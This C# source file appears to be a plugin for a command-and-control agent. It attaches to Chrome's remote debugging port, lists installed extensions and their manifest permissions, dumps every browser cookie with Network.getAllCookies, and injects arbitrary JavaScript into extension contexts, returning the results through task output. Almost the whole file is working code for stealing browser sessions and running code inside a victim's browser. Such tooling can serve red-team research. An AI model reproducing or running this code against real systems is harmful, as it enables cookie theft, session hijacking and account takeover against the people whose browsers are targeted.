using Agent.Models;
using Agent.Interfaces;
using cursed.Models;
using System.Text.Json;

namespace Agent
{
    public partial class Plugin : IInteractivePlugin, IFilePlugin
    {
        private static readonly HttpClient _httpClient = new HttpClient();
        internal List<string> GetPermissionsFromManifest(ExtensionManifest manifest)
        {
            List<string> permissions = new List<string>();
            foreach (var permission in manifest.result.value.permissions)
            {
                permissions.Add(permission);
            }

            return permissions;
        }
        internal async Task<string> InjectGetAllCookiesAsync(ChromeJsonObject extension, string task_id)
        {
            using (var webSocket = new System.Net.WebSockets.ClientWebSocket())
            {
                try
                {
                    await webSocket.ConnectAsync(new Uri(extension.webSocketDebuggerUrl), CancellationToken.None);
                }
                catch (Exception e)
                {
                    ReturnOutput(e.ToString(), task_id);
                    return string.Empty;
                }

                DebugEvaluator message = new DebugEvaluator("Network.getAllCookies");

                if (!await WebSocketHelper.TrySendMessage(webSocket, message.toJson()))
                {
                    return string.Empty;
                }

                return await WebSocketHelper.ReceiveMessage(webSocket);
            }
        }
        internal async Task<string> InjectJsAsync(string id, string jsCode, CursedConfig config, string task_id)
        {
            var extensions = await GetExtensionsAsync(config, task_id);

            foreach (var extension in extensions)
            {
                if (extension.id == id)
                {
                    return await InjectJsAsync(jsCode, new Uri(extension.webSocketDebuggerUrl), task_id);
                }
            }
            return "Failed to identify specified extension.";
        }
        internal async Task<(bool Success, string Response)> TryInjectJsAsync(ChromeJsonObject extension, string jsCode, string task_id)
        {
            try
            {
                string response = await InjectJsAsync(jsCode, new Uri(extension.webSocketDebuggerUrl), task_id);
                return (!string.IsNullOrEmpty(response), response);
            }
            catch (Exception e)
            {
                ReturnOutput(e.ToString(), task_id);
                return (false, string.Empty);
            }
        }
        internal async Task<string> InjectJsAsync(string jsCode, Uri uri, string task_id)
        {
            using (var webSocket = new System.Net.WebSockets.ClientWebSocket())
            {
                try
                {
                    await webSocket.ConnectAsync(uri, CancellationToken.None);
                }
                catch (Exception e)
                {
                    ReturnOutput(e.ToString(), task_id);
                    return string.Empty;
                }

                var message = new RuntimeEvaluator(jsCode);
                if (!await WebSocketHelper.TrySendMessage(webSocket, message.toJson()))
                {
                    return string.Empty;
                }
                return await WebSocketHelper.ReceiveMessage(webSocket);
            }
        }
        internal async Task<List<ChromeJsonObject>> GetExtensionsAsync(CursedConfig config, string task_id)
        {
            List<ChromeJsonObject> extensions = new List<ChromeJsonObject>();
            try
            {
                string targetsUrl = $"http://localhost:{config.debug_port}/json/list";
                string targetsJson = await _httpClient.GetStringAsync(targetsUrl);

                if (this.config.debug)
                {
                    ReturnOutput(targetsJson, task_id);
                }

                List<ChromeJsonObject>? targets = WireJson.Deserialize<List<ChromeJsonObject>>(targetsJson);
                if (targets is not null)
                {
                    foreach (var target in targets)
                    {
                        if (target.url is not null && target.url.StartsWith("chrome-extension"))
                        {
                            extensions.Add(target);
                        }
                    }
                }
            }
            catch (Exception e)
            {
                ReturnOutput(e.ToString(), task_id);
            }
            return extensions;
        }
        internal async Task<List<ChromeJsonObject>> GetEverythingAsync(CursedConfig config, string task_id)
        {
            try
            {
                string targetsUrl = $"http://localhost:{config.debug_port}/json/list";
                string targetsJson = await _httpClient.GetStringAsync(targetsUrl);

                if (this.config.debug)
                {
                    ReturnOutput(targetsJson, task_id);
                }

                return WireJson.Deserialize<List<ChromeJsonObject>>(targetsJson) ?? new List<ChromeJsonObject>();
            }
            catch (Exception e)
            {
                ReturnOutput(e.ToString(), task_id);
            }
            return new List<ChromeJsonObject>();
        }
        internal async Task<ExtensionManifest?> GetManifestFromExtensionAsync(ChromeJsonObject extension, string task_id)
        {
            if (this.config.debug)
            {
                ReturnOutput(extension.id + Environment.NewLine, task_id);
            }

            var (ok, response) = await TryInjectJsAsync(extension, "chrome.runtime.getManifest()", task_id);
            if (!ok)
            {
                ReturnOutput("Error getting manifest for " + extension.id + " " + response, task_id);
                return null;
            }

            if (this.config.debug)
            {
                ReturnOutput(response, task_id);
            }

            try
            {
                using JsonDocument responseJsonDocument = JsonDocument.Parse(response);
                JsonElement responseRoot = responseJsonDocument.RootElement;

                if (!responseRoot.TryGetProperty("result", out JsonElement resultElement))
                {
                    ReturnOutput("Failure parsing manifest from result.", task_id);
                    return null;
                }

                return WireJson.Deserialize<ExtensionManifest>(resultElement.GetRawText());
            }
            catch (Exception e)
            {
                ReturnOutput("Failure parsing manifest." + Environment.NewLine + e.ToString(), task_id);
                return null;
            }
        }
    }
}
